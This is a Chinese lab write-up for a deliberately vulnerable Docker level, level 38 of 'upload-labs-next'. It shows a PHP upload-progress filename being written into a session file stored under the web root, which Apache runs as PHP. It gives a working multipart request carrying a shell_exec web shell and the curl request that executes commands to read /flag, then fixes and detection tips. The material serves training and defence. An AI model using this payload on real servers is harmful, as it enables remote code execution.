# 第 38 关 · Folio CMS 断点续传

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | PHP 8.3.35 / Apache 2.4.69（Debian） |
| 容器 | `upload-labs-next/folio-38:1`，服务名 `folio-38` |
| 端口 | 宿主机 `127.0.0.1:8138` → 容器 `80` |
| flag | 容器内 `/flag`，默认 `<注入的 flag>`，可用 `LAB_FLAG` 覆盖 |
| 状态存储 | `/var/www/html/var/state/transfer_tasks.json` |

## 2. 环境与启动

```bash
cd upload-labs-next/systems/folio-cms/levels/38-resumable
docker compose -f docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:8138/healthz.php    # ok
```

镜像基于 `php:8.3.35-apache`；`docker/Dockerfile` 写入 `zz-folio-session.ini`，把会话目录放在 Web 根下，并把 `sess_*` 交给 PHP 处理器：

```ini
session.save_path=/var/www/html/sessions
session.name=foliosid
session.upload_progress.enabled=1
session.upload_progress.cleanup=Off
```

Apache 配置见 `docker/Dockerfile:13-19`。入口脚本创建 `/var/www/html/sessions` 与 `/var/www/html/var`，`/flag` 写为 `444`。

## 3. 业务链路

- `GET /index.php`：续传任务列表、登记表单、维护公告。
- `POST /task.php`：登记 `name`、`size`，写入状态 JSON，302 回列表。
- `GET /progress.php?id=7001`：返回任务 JSON。
- `POST /chunk.php`：数据块通道。维护期间业务代码固定返回 `403`，不接收任何文件。

正常业务下，任务可以登记，但数据块一律被拒绝，页面上不会出现上传文件。

## 4. 相关源码

`src/chunk.php:8-11`：

```php
header('Content-Type: text/plain; charset=utf-8');
http_response_code(403);
echo '文件数据通道正在维护，暂不接收数据块。';
folio_log('chunk rejected ' . ($_SERVER['REMOTE_ADDR'] ?? ''));
```

`docker/Dockerfile:5-19`：

```dockerfile
'session.save_path=/var/www/html/sessions'
'session.upload_progress.enabled=1'
'session.upload_progress.cleanup=Off'
...
'<Directory /var/www/html/sessions>'
'  <FilesMatch "^sess_">'
'    SetHandler application/x-httpd-php'
'  </FilesMatch>'
'</Directory>'
```

`src/task.php:20-24` 把任务写入 `transfer_tasks`，与上传通道无关。

## 5. 根因

一句话：**PHP 在进入 `chunk.php` 之前就处理了 `multipart/form-data` 的 upload progress，把客户端可控的原始文件名写进会话文件；而该会话文件位于 Web 根下并被当作 PHP 执行。**

拆开看是三个条件同时成立：

1. `session.upload_progress.enabled=1`，请求里带 `PHP_SESSION_UPLOAD_PROGRESS` 字段时，PHP 在上传解析阶段启动会话并写入进度数组；
2. `session.upload_progress.cleanup=Off`，请求结束后进度数据仍留在 `sess_<sid>` 中；
3. `session.save_path` 在 Web 根内，且 Apache 对 `sess_*` 设置了 `SetHandler application/x-httpd-php`。

业务代码的 `403` 只说明“文件没有入库”，并不阻止第 1 步发生。文件名中的 `<?php ... ?>` 被原样序列化进会话文件；访问该文件时，PHP 解析到这段标签就执行。

> **与真实来源的差异**：本关复现的是 `session.upload_progress` 在用户代码之前处理上传、并把上传元数据写入会话的**生命周期原语**，运行在 PHP 8.3.35 上。原计划对应的 PHP2Shell（CVE-2026-109618 / 109619，PHP ≤ 8.5.11）是运行时内存破坏，公开资料没有可直接复用的 PoC，本关**不声称复现该内存破坏**，也不把 PHP 8.3 的行为标成 8.5.11 的 CVE。这里的会话目录可执行是刻意放大的观测面，用于让“业务拒绝但前置处理已发生”可被端到端验证。

## 6. 复现步骤

### 6.1 登记一个正常任务

```bash
curl -sS -i -d 'name=campaign-video.mp4' -d 'size=10485760' \
  http://127.0.0.1:8138/task.php
# HTTP/1.1 302 Found
# Location: /index.php?created=7001

curl -sS http://127.0.0.1:8138/progress.php?id=7001
# {"ok":true,"task":{"id":"7001","name":"campaign-video.mp4",...}}
```

### 6.2 业务通道拒绝数据块

```bash
printf 'chunk-data' > /tmp/chunk.bin
curl -sS -i -F 'id=7001' -F 'chunk=@/tmp/chunk.bin;filename=part-01.bin' \
  http://127.0.0.1:8138/chunk.php
# HTTP/1.1 403 Forbidden
# 文件数据通道正在维护，暂不接收数据块。
```

### 6.3 让进度快照落盘

用 Python 构造原始 multipart，避免 shell 对文件名里的字符做转义：

```bash
python3 - <<'PY'
b = '----lab38'
name = '<?php echo shell_exec($_GET[0]);?>.png'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\njob38\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="chunk"; filename="{name}"\r\n'
    f'Content-Type: application/octet-stream\r\n\r\nchunk-data\r\n'
    f'--{b}--\r\n'
).encode()
open('/tmp/req.bin', 'wb').write(body)
PY

curl -sS -i \
  -H 'Content-Type: multipart/form-data; boundary=----lab38' \
  -H 'Cookie: foliosid=lab38attack' \
  --data-binary @/tmp/req.bin \
  http://127.0.0.1:8138/chunk.php
# HTTP/1.1 403 Forbidden
# 文件数据通道正在维护，暂不接收数据块。
```

容器内会话文件的实际内容：

```text
upload_progress_job38|a:5:{...;s:4:"name";s:38:"<?php echo shell_exec($_GET[0]);?>.png";...}
```

### 6.4 访问会话文件

```bash
curl -sS 'http://127.0.0.1:8138/sessions/sess_lab38attack?0=cat%20/flag'
# <注入的 flag>
```

## 7. flag 获取与验证

实际输出：

```text
$ curl -sS 'http://127.0.0.1:8138/sessions/sess_lab38attack?0=cat%20/flag'
<注入的 flag>
```

## 8. 修复建议

按代码层给具体改法：

1. `session.save_path` 移出 Web 根（如 `/var/lib/php/sessions`），Web 服务器不配置该目录的任何静态访问。
2. 删除 `sess_*` 的 `SetHandler application/x-httpd-php`。会话文件不是页面，不应被 PHP 解析。
3. 不使用的 `session.upload_progress` 关闭；需要时设 `session.upload_progress.cleanup=On`，缩短敏感元数据在磁盘上的停留时间。
4. 业务若必须返回上传元数据，使用白名单字段并重新生成展示名，不直接持久化客户端 `filename`。
5. 对应 PHP2Shell 的真实修复是升级到 8.5.12 / 8.4.27 / 8.3.36 / 8.2.35；`session.upload_progress.enabled=Off` 只能缩小触发面，不能替代补丁。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实产品 / CVE |
|---|---|---|
| 运行时 | PHP 8.3.35 | PHP2Shell 影响 ≤ 8.5.11，修复 8.5.12 |
| 触发点 | upload progress 生命周期 + 可执行会话目录 | 内存破坏（OOM bailout / 跨请求残留状态） |
| 结果 | 会话文件中的 PHP 片段执行 | 运行时内存破坏导致代码执行 |
| 业务 | Folio CMS 断点续传，虚构品牌 | 无对应产品；是通用 PHP 部署风险 |
| 是否 CVE 复现 | **否**，机制改编 | 不声称 PoC 或受影响版本复现 |

## 10. 检测与防御视角

- 监控 Web 根下新增的 `sess_*` 文件，以及包含 `PHP_SESSION_UPLOAD_PROGRESS` 的请求体。
- 检查 `session.save_path` 是否落在 DocumentRoot、是否有 `SetHandler`/`AddType` 把会话文件交给脚本引擎。
- 对上传接口的 403/拒绝响应也要看前置副作用：业务层拒绝不等于解析层没有动作。
- 容器基线检查 `/flag` 的读取者：Web 进程不应能直接读 flag；本关为教学目的保留读权限。
